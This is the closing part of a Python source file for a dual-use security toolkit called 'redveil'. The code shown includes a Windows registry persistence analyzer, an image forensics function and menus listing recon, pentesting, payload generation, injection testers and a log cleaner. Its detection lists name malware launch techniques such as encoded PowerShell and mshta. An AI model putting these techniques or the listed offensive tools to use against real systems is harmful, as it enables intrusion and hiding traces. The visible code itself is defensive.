            if safe in val_lower:
                return "safe"
        # Check suspicious indicators
        for ind in sus_indicators:
            if ind in val_lower:
                return "suspicious"
        # Unsigned / unusual paths
        if val_lower and not any(p in val_lower for p in [
            "program files", "system32", "syswow64", "windows\\",
            "microsoft\\", "\\appdata\\local\\", "\\appdata\\roaming\\"
        ]):
            return "unknown"
        return "safe"

    def parse_reg_entries(output):
        """Parse reg query output into (name, value) pairs."""
        entries = []
        for line in output.splitlines():
            line = line.strip()
            if not line or line.startswith("HKEY_"):
                continue
            for rtype in ["REG_EXPAND_SZ", "REG_SZ"]:
                if rtype in line:
                    parts = line.split(rtype, 1)
                    name = parts[0].strip()
                    value = parts[1].strip() if len(parts) > 1 else ""
                    if name and not name.startswith("("):
                        entries.append((name, value))
                    break
        return entries

    # ── 1. Autorun / Run keys ──
    autorun_keys = [
        (r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run", "User Startup"),
        (r"HKCU\Software\Microsoft\Windows\CurrentVersion\RunOnce", "User RunOnce"),
        (r"HKLM\Software\Microsoft\Windows\CurrentVersion\Run", "System Startup"),
        (r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunOnce", "System RunOnce"),
        (r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunServices", "RunServices (legacy)"),
        (r"HKLM\Software\Microsoft\Windows\CurrentVersion\RunServicesOnce", "RunServicesOnce (legacy)"),
    ]

    print(f"{C.BOLD}[1] Autorun Programs:{C.RESET}\n")
    autorun_found = 0
    for key, label in autorun_keys:
        try:
            result = _run(["reg", "query", key], capture_output=True, text=True, timeout=10)
            if result.returncode != 0:
                continue
            entries = parse_reg_entries(result.stdout)
            if not entries:
                continue

            safe_count = 0
            for name, value in entries:
                status = classify_entry(name, value)
                autorun_found += 1
                if status == "suspicious":
                    suspicious_total.append((label, name, value))
                    print(f"  {C.RED}[!!!] {label} > {name}{C.RESET}")
                    print(f"       {C.RED}{value[:80]}{C.RESET}")
                elif status == "unknown":
                    print(f"  {C.YELLOW}[?] {label} > {name}{C.RESET}")
                    print(f"       {C.DIM}{value[:80]}{C.RESET}")
                else:
                    safe_count += 1
            if safe_count:
                print(f"  {C.GREEN}[+] {label}: {safe_count} known-safe entries{C.RESET}")
        except Exception:
            pass
    if autorun_found == 0:
        print(f"  {C.GREEN}[+] No autorun entries found{C.RESET}")

    # ── 2. Winlogon persistence (only shell/userinit - actual persistence vectors) ──
    print(f"\n{C.BOLD}[2] Winlogon Persistence:{C.RESET}\n")
    try:
        result = _run(
            ["reg", "query", r"HKLM\Software\Microsoft\Windows NT\CurrentVersion\Winlogon"],
            capture_output=True, text=True, timeout=10
        )
        entries = parse_reg_entries(result.stdout)
        # Only check actual persistence fields
        persistence_fields = {"shell", "userinit", "taskman", "appsetup", "ginadll"}
        for name, value in entries:
            if name.lower() in persistence_fields:
                val_lower = value.lower()
                # Default safe values
                if name.lower() == "shell" and val_lower.strip() == "explorer.exe":
                    print(f"  {C.GREEN}[OK]{C.RESET} Shell = explorer.exe (default)")
                elif name.lower() == "userinit" and "userinit.exe" in val_lower and "," not in val_lower.replace("userinit.exe,", "").strip():
                    print(f"  {C.GREEN}[OK]{C.RESET} Userinit = default")
                else:
                    print(f"  {C.RED}[!!!] {name} = {value}{C.RESET}")
                    print(f"       {C.RED}Non-default Winlogon value - possible persistence!{C.RESET}")
                    suspicious_total.append(("Winlogon", name, value))
    except Exception:
        pass

    # ── 3. Image File Execution Options (debugger hijack) ──
    print(f"\n{C.BOLD}[3] Image File Execution Options (debugger hijack):{C.RESET}\n")
    try:
        result = _run(
            ["reg", "query", r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options", "/s", "/v", "Debugger"],
            capture_output=True, text=True, timeout=15
        )
        if "Debugger" in result.stdout:
            for line in result.stdout.splitlines():
                line = line.strip()
                if "HKEY_" in line:
                    exe_name = line.rsplit("\\", 1)[-1]
                elif "Debugger" in line and "REG_SZ" in line:
                    debugger_val = line.split("REG_SZ", 1)[-1].strip()
                    print(f"  {C.RED}[!!!] {exe_name} -> Debugger: {debugger_val}{C.RESET}")
                    suspicious_total.append(("IFEO Debugger", exe_name, debugger_val))
        else:
            print(f"  {C.GREEN}[+] No debugger hijacks found{C.RESET}")
    except Exception:
        print(f"  {C.GREEN}[+] No debugger hijacks found{C.RESET}")

    # ── 4. Suspicious Scheduled Tasks ──
    print(f"\n{C.BOLD}[4] Suspicious Scheduled Tasks:{C.RESET}\n")
    sus_tasks_found = 0
    try:
        tasks = _run(
            ["schtasks", "/query", "/fo", "CSV", "/v"],
            capture_output=True, text=True, timeout=30
        )
        task_sus_indicators = [
            "powershell", "cmd /c", "cmd.exe /c", "http:", "https:",
            "\\temp\\", "\\appdata\\local\\temp", "\\downloads\\",
            "mshta", "wscript", "cscript", ".vbs", ".hta", ".ps1",
            "bypass", "-enc ", "hidden",
        ]
        seen_tasks = set()
        for line in tasks.stdout.splitlines():
            lower = line.lower()
            if any(s in lower for s in task_sus_indicators):
                cols = line.split(",")
                if len(cols) > 1:
                    task_name = cols[1].strip('"')
                    if task_name in seen_tasks or not task_name:
                        continue
                    seen_tasks.add(task_name)
                    action = cols[-1].strip('"')[:60] if cols[-1] else ""
                    # Skip known Microsoft tasks
                    if any(ms in task_name.lower() for ms in ["microsoft\\", "windows\\", "google\\", "mozilla\\"]):
                        continue
                    sus_tasks_found += 1
                    suspicious_total.append(("Scheduled Task", task_name, action))
                    print(f"  {C.RED}[!]{C.RESET} {task_name}")
                    print(f"      {C.DIM}{action}{C.RESET}")
    except Exception:
        pass
    if sus_tasks_found == 0:
        print(f"  {C.GREEN}[+] No suspicious scheduled tasks{C.RESET}")

    # ── 5. Services from non-standard locations ──
    print(f"\n{C.BOLD}[5] Services from Non-Standard Locations:{C.RESET}\n")
    sus_services = 0
    try:
        svcs = _run(
            ["powershell", "-Command",
             "Get-WmiObject win32_service | Where-Object { $_.PathName -and $_.PathName -notmatch 'system32|SysWOW64|Program Files|Windows|winsxs' } | Select-Object Name, PathName, State, StartMode | ConvertTo-Json"],
            capture_output=True, text=True, timeout=30
        )
        services = json.loads(svcs.stdout) if svcs.stdout.strip() else []
        if isinstance(services, dict):
            services = [services]
        for svc in services:
            name = svc.get("Name", "?")
            path = svc.get("PathName", "?")
            state = svc.get("State", "?")
            start = svc.get("StartMode", "?")
            path_lower = path.lower()
            # Skip well-known services
            if any(k in path_lower for k in ["google", "mozilla", "steam", "nvidia",
                                               "realtek", "intel", "amd", "dell", "hp",
                                               "lenovo", "asus", "msi", "razer"]):
                continue
            sus_services += 1
            print(f"  {C.YELLOW}[?]{C.RESET} {name} ({state}, {start})")
            print(f"      {C.DIM}{path[:80]}{C.RESET}")
    except Exception:
        pass
    if sus_services == 0:
        print(f"  {C.GREEN}[+] All services from standard locations{C.RESET}")

    # ── 6. AppInit_DLLs (DLL injection persistence) ──
    print(f"\n{C.BOLD}[6] DLL Persistence (AppInit / Known DLLs):{C.RESET}\n")
    dll_persistence = False
    for key in [r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows",
                r"HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows NT\CurrentVersion\Windows"]:
        try:
            result = _run(["reg", "query", key, "/v", "AppInit_DLLs"], capture_output=True, text=True, timeout=10)
            for line in result.stdout.splitlines():
                if "AppInit_DLLs" in line and "REG_SZ" in line:
                    value = line.split("REG_SZ", 1)[-1].strip()
                    if value and value != " ":
                        print(f"  {C.RED}[!!!] AppInit_DLLs: {value}{C.RESET}")
                        print(f"       {C.RED}DLLs loaded into EVERY process - common malware technique!{C.RESET}")
                        suspicious_total.append(("AppInit_DLLs", key, value))
                        dll_persistence = True
        except Exception:
            pass
    if not dll_persistence:
        print(f"  {C.GREEN}[+] No DLL injection persistence found{C.RESET}")

    # ── Summary ──
    print(f"\n{C.RED}{'=' * 60}{C.RESET}")
    if suspicious_total:
        print(f"\n{C.RED}{C.BOLD}  [!!!] {len(suspicious_total)} SUSPICIOUS ENTRIES FOUND:{C.RESET}\n")
        for i, (cat, name, value) in enumerate(suspicious_total, 1):
            print(f"  {C.RED}{i}. [{cat}] {name}{C.RESET}")
            print(f"     {C.DIM}{value[:70]}{C.RESET}")
        print(f"\n{C.YELLOW}  Investigate these entries - they may indicate malware persistence.{C.RESET}")
    else:
        print(f"\n{C.GREEN}{C.BOLD}  [+] No suspicious persistence mechanisms detected{C.RESET}")
        print(f"  {C.GREEN}  Registry looks clean.{C.RESET}")


def image_forensics():
    header("IMAGE FORENSICS")
    path = input(f"{C.GREEN}[+] Image path: {C.RESET}").strip().strip('"')
    if not path or not os.path.isfile(path):
        print(f"{C.RED}[!] File not found{C.RESET}")
        return

    with open(path, "rb") as f:
        data = f.read()

    size = len(data)
    print(f"\n{C.BOLD}[1] Basic Info:{C.RESET}")
    print(f"  File: {os.path.basename(path)}")
    print(f"  Size: {size} bytes ({size/1024:.1f} KB)")

    # Detect type
    if data[:4] == b'\x89PNG':
        img_type = "PNG"
    elif data[:3] == b'\xff\xd8\xff':
        img_type = "JPEG"
    elif data[:6] in (b'GIF87a', b'GIF89a'):
        img_type = "GIF"
    elif data[:2] == b'BM':
        img_type = "BMP"
    else:
        img_type = "Unknown"
    print(f"  Type: {img_type}")

    # EXIF for JPEG
    if img_type == "JPEG":
        print(f"\n{C.BOLD}[2] EXIF Metadata:{C.RESET}")
        # Find APP1 (EXIF) marker - may not be at offset 2
        exif_offset = -1
        pos = 2
        while pos < min(len(data) - 4, 65536):
            if data[pos] == 0xFF and data[pos+1] in range(0xE0, 0xEF + 1):
                seg_len = struct.unpack(">H", data[pos+2:pos+4])[0]
                if data[pos+1] == 0xE1:  # APP1 = EXIF
                    exif_offset = pos
                    break
                pos += 2 + seg_len
            elif data[pos] == 0xFF:
                pos += 1
            else:
                break
        if exif_offset >= 0:
            exif_len = struct.unpack(">H", data[exif_offset+2:exif_offset+4])[0]
            exif_data = data[exif_offset+4:exif_offset+2+exif_len]
            # Look for text strings in EXIF
            strings = re.findall(rb'[\x20-\x7e]{6,}', exif_data)
            keywords = ["gps", "lat", "lon", "camera", "make", "model", "software",
                        "author", "artist", "copyright", "date", "time", "iphone",
                        "samsung", "canon", "nikon", "sony", "huawei", "pixel"]
            found_exif = False
            for s in strings:
                s_decoded = s.decode(errors="ignore")
                if any(k in s_decoded.lower() for k in keywords) or len(s_decoded) > 20:
                    print(f"    {C.WHITE}{s_decoded[:80]}{C.RESET}")
                    found_exif = True
            if not found_exif:
                print(f"    {C.DIM}No significant EXIF data found{C.RESET}")

            # GPS detection
            if b'GPS' in exif_data:
                print(f"    {C.RED}[!] GPS data may be present in EXIF!{C.RESET}")
        else:
            print(f"    {C.DIM}No EXIF (APP1) marker found{C.RESET}")

    # Hidden data after image
    print(f"\n{C.BOLD}[{'3' if img_type == 'JPEG' else '2'}] Hidden Data Check:{C.RESET}")

    if img_type == "JPEG":
        # Find JPEG end marker
        eoi = data.rfind(b'\xff\xd9')
        if eoi > 0 and eoi + 2 < len(data):
            extra = len(data) - eoi - 2
            print(f"  {C.RED}[!] {extra} bytes found AFTER JPEG end marker!{C.RESET}")
            preview = data[eoi+2:eoi+52]
            print(f"  {C.DIM}Preview: {preview[:40]}{C.RESET}")
            # Check if it's a ZIP (common stego technique)
            if preview[:2] == b'PK':
                print(f"  {C.RED}[!] Hidden ZIP archive detected! (try: unzip {path}){C.RESET}")
            elif preview[:4] == b'Rar!':
                print(f"  {C.RED}[!] Hidden RAR archive detected!{C.RESET}")
        else:
            print(f"  {C.GREEN}[+] No data after JPEG end marker{C.RESET}")

    elif img_type == "PNG":
        iend = data.find(b'IEND')
        if iend > 0 and iend + 8 < len(data):
            extra = len(data) - iend - 8
            print(f"  {C.RED}[!] {extra} bytes found AFTER PNG IEND chunk!{C.RESET}")
        else:
            print(f"  {C.GREEN}[+] No data after PNG end{C.RESET}")

    elif img_type == "BMP":
        bmp_size = struct.unpack_from("<I", data, 2)[0]
        if bmp_size > 0 and len(data) > bmp_size:
            print(f"  {C.RED}[!] {len(data) - bmp_size} bytes appended after BMP data!{C.RESET}")
        elif bmp_size == 0:
            print(f"  {C.YELLOW}[?] BMP header size field is 0 (non-standard encoder){C.RESET}")
        else:
            print(f"  {C.GREEN}[+] No extra data in BMP{C.RESET}")

    # Entropy
    freq = [0] * 256
    for b in data:
        freq[b] += 1
    entropy = -sum((f/size) * math.log2(f/size) for f in freq if f > 0)
    print(f"\n{C.BOLD}[*] Entropy: {entropy:.4f} bits/byte{C.RESET}")

    # File hashes
    print(f"\n{C.BOLD}[*] Hashes:{C.RESET}")
    print(f"  MD5:    {hashlib.md5(data).hexdigest()}")
    print(f"  SHA256: {hashlib.sha256(data).hexdigest()}")

    # Use exiftool if available
    exiftool = shutil.which("exiftool")
    if exiftool:
        print(f"\n{C.BOLD}[*] ExifTool Output:{C.RESET}")
        try:
            result = _run([exiftool, path], capture_output=True, text=True, timeout=15)
            for line in result.stdout.splitlines()[:30]:
                line = line.strip()
                if any(k in line.lower() for k in ["gps", "date", "camera", "make", "model",
                                                       "software", "author", "copyright", "serial"]):
                    print(f"  {C.YELLOW}{line}{C.RESET}")
                else:
                    print(f"  {C.DIM}{line}{C.RESET}")
        except Exception:
            pass


def menu_print(options, prompt):
    tw = term_width()
    pad = max((tw - 50) // 2, 0)
    prefix = " " * pad
    for key, label, _ in options:
        color = C.DIM if key == "0" else C.RED
        print(f"{prefix}  {color}[{key}]{C.RESET} {label}")
    return input(f"\n{prefix}  {C.RED}{prompt}{C.RESET}").strip()


LONG_TOOLS = {vuln_scan, network_scan, subdomain_enum, dir_scan, opsec_check,
              username_osint, cert_transparency, cms_scanner, sqli_tester,
              xss_scanner, lfi_rfi_tester, browser_forensics, process_monitor,
              log_cleaner, wifi_analyzer, vuln_test_server}

def run_menu_tool(options, choice):
    for key, label, func in options:
        if choice == key and func:
            if func in LONG_TOOLS:
                func()
                pause()
            else:
                run_with_pager(func, label.upper())
            break


def menu_recon():
    while True:
        header("RECON & OSINT")
        options = [
            ("1", "Port Scanner", port_scan),
            ("2", "WHOIS Lookup", whois_lookup),
            ("3", "DNS Lookup", dns_lookup),
            ("4", "Subdomain Enumeration", subdomain_enum),
            ("5", "Directory / Path Scanner", dir_scan),
            ("6", "Banner Grabbing", banner_grab),
            ("7", "HTTP Headers Analysis", http_headers),
            ("8", "Reverse DNS Lookup", reverse_dns),
            ("9", "GeoIP Lookup", geo_ip),
            ("a", "Email OSINT", email_osint),
            ("b", "Username OSINT (Sherlock)", username_osint),
            ("c", "Tech Stack Detector", tech_stack_detect),
            ("d", "Google Dork Generator", google_dorking),
            ("e", "Certificate Transparency", cert_transparency),
            ("f", "Wayback Machine Lookup", wayback_lookup),
            ("g", "Social Media Footprint", social_media_scraper),
            ("0", "Back", None),
        ]
        choice = menu_print(options, "redveil/recon>")
        if choice == "0":
            return
        run_menu_tool(options, choice)


def menu_network():
    while True:
        header("NETWORK PENTESTING")
        options = [
            ("1", "Network Scanner (Ping Sweep)", network_scan),
            ("2", "TCP Port Check", tcp_port_check),
            ("3", "Traceroute", traceroute),
            ("4", "Banner Grabbing", banner_grab),
            ("5", "Web Vulnerability Scanner", vuln_scan),
            ("6", "GeoIP Lookup", geo_ip),
            ("7", "ARP Spoof Detector", arp_spoof_detect),
            ("8", "WiFi Analyzer", wifi_analyzer),
            ("9", "Packet Sniffer / Monitor", packet_sniffer),
            ("a", "SSL/TLS Analyzer", ssl_tls_analyzer),
            ("b", "WAF / Firewall Detector", waf_detector),
            ("c", "Service Fingerprinting", service_fingerprint),
            ("0", "Back", None),
        ]
        choice = menu_print(options, "redveil/network>")
        if choice == "0":
            return
        run_menu_tool(options, choice)


def menu_opsec():
    while True:
        header("OPSEC TOOLS")
        options = [
            ("1", "OPSEC Full Check + Auto-Fix", opsec_check),
            ("2", "Check Your Public IP", check_my_ip),
            ("3", "DNS Leak Test", dns_leak_test),
            ("4", "MAC Address Info", mac_info),
            ("5", "File Metadata Checker", metadata_check),
            ("6", "Password Generator", password_generator),
            ("7", "Hash Tool", hash_tool),
            ("8", "System Info", system_info),
            ("9", "Active Connections", connection_check),
            ("a", "Secure File Delete (Shred)", secure_delete),
            ("b", "Clipboard Cleaner", clipboard_cleaner),
            ("c", "Browser Forensics", browser_forensics),
            ("d", "USB Device History", usb_history),
            ("e", "Log Viewer / Cleaner", log_cleaner),
            ("f", "Process Monitor", process_monitor),
            ("0", "Back", None),
        ]
        choice = menu_print(options, "redveil/opsec>")
        if choice == "0":
            return
        run_menu_tool(options, choice)


def menu_crypto():
    while True:
        header("CRYPTO & PASSWORDS")
        options = [
            ("1", "Password Strength Analyzer", password_strength),
            ("2", "Password Generator", password_generator),
            ("3", "Encryption / Decryption Tool", encryption_tool),
            ("4", "Hash Tool (MD5/SHA/etc)", hash_tool),
            ("5", "Steganography (LSB)", steganography_tool),
            ("6", "JWT Decoder", jwt_decoder),
            ("0", "Back", None),
        ]
        choice = menu_print(options, "redveil/crypto>")
        if choice == "0":
            return
        run_menu_tool(options, choice)


def menu_exploit():
    while True:
        header("EXPLOIT & VULN")
        options = [
            ("1", "CVE / Vulnerability Search", cve_search),
            ("2", "Payload Generator", payload_generator),
            ("3", "SQL Injection Tester", sqli_tester),
            ("4", "XSS Scanner", xss_scanner),
            ("5", "LFI / RFI Tester", lfi_rfi_tester),
            ("6", "CMS Scanner (WP/Joomla/etc)", cms_scanner),
            ("7", "Web Vulnerability Scanner", vuln_scan),
            ("8", "Vulnerable Test Server (local)", vuln_test_server),
            ("0", "Back", None),
        ]
        choice = menu_print(options, "redveil/exploit>")
        if choice == "0":
            return
        run_menu_tool(options, choice)


def menu_forensics():
    while True:
        header("FORENSICS & ANALYSIS")
        options = [
            ("1", "File Analyzer", file_analyzer),
            ("2", "Malware Hash Checker", malware_hash_check),
            ("3", "Registry Analyzer (Persistence)", registry_analyzer),
            ("4", "Image Forensics (EXIF/Steg)", image_forensics),
            ("5", "Browser Forensics", browser_forensics),
            ("6", "USB Device History", usb_history),
            ("7", "Process Monitor", process_monitor),
            ("0", "Back", None),
        ]
        choice = menu_print(options, "redveil/forensics>")
        if choice == "0":
            return
        run_menu_tool(options, choice)


def main():
    while True:
        header("MAIN MENU")
        menus = [
            ("1", "Recon & OSINT", menu_recon),
            ("2", "Network Pentesting", menu_network),
            ("3", "OPSEC Tools", menu_opsec),
            ("4", "Crypto & Passwords", menu_crypto),
            ("5", "Exploit & Vuln", menu_exploit),
            ("6", "Forensics & Analysis", menu_forensics),
            ("0", "Exit", None),
        ]
        choice = menu_print(menus, "redveil>")

        if choice == "0":
            return

        for key, _, func in menus:
            if choice == key and func:
                func()
                break


def _enable_vt_processing():
    """Enable ANSI/VT escape code processing on Windows without spawning cmd.exe."""
    if os.name != "nt":
        return
    try:
        import ctypes
        kernel32 = ctypes.windll.kernel32
        # STD_OUTPUT_HANDLE = -11
        h = kernel32.GetStdHandle(-11)
        mode = ctypes.c_ulong()
        kernel32.GetConsoleMode(h, ctypes.byref(mode))
        # ENABLE_VIRTUAL_TERMINAL_PROCESSING = 0x0004
        # ENABLE_PROCESSED_OUTPUT = 0x0001
        kernel32.SetConsoleMode(h, mode.value | 0x0004 | 0x0001)
        # Also enable on stderr (STD_ERROR_HANDLE = -12)
        h2 = kernel32.GetStdHandle(-12)
        mode2 = ctypes.c_ulong()
        kernel32.GetConsoleMode(h2, ctypes.byref(mode2))
        kernel32.SetConsoleMode(h2, mode2.value | 0x0004 | 0x0001)
    except Exception:
        pass


if __name__ == "__main__":
    if os.name == "nt":
        _enable_vt_processing()
        sys.stdout.reconfigure(encoding="utf-8")
    try:
        main()
    except KeyboardInterrupt:
        pass
    finally:
        clear()
        print(f"\n{C.CYAN}[*] Goodbye. Stay safe.{C.RESET}\n")
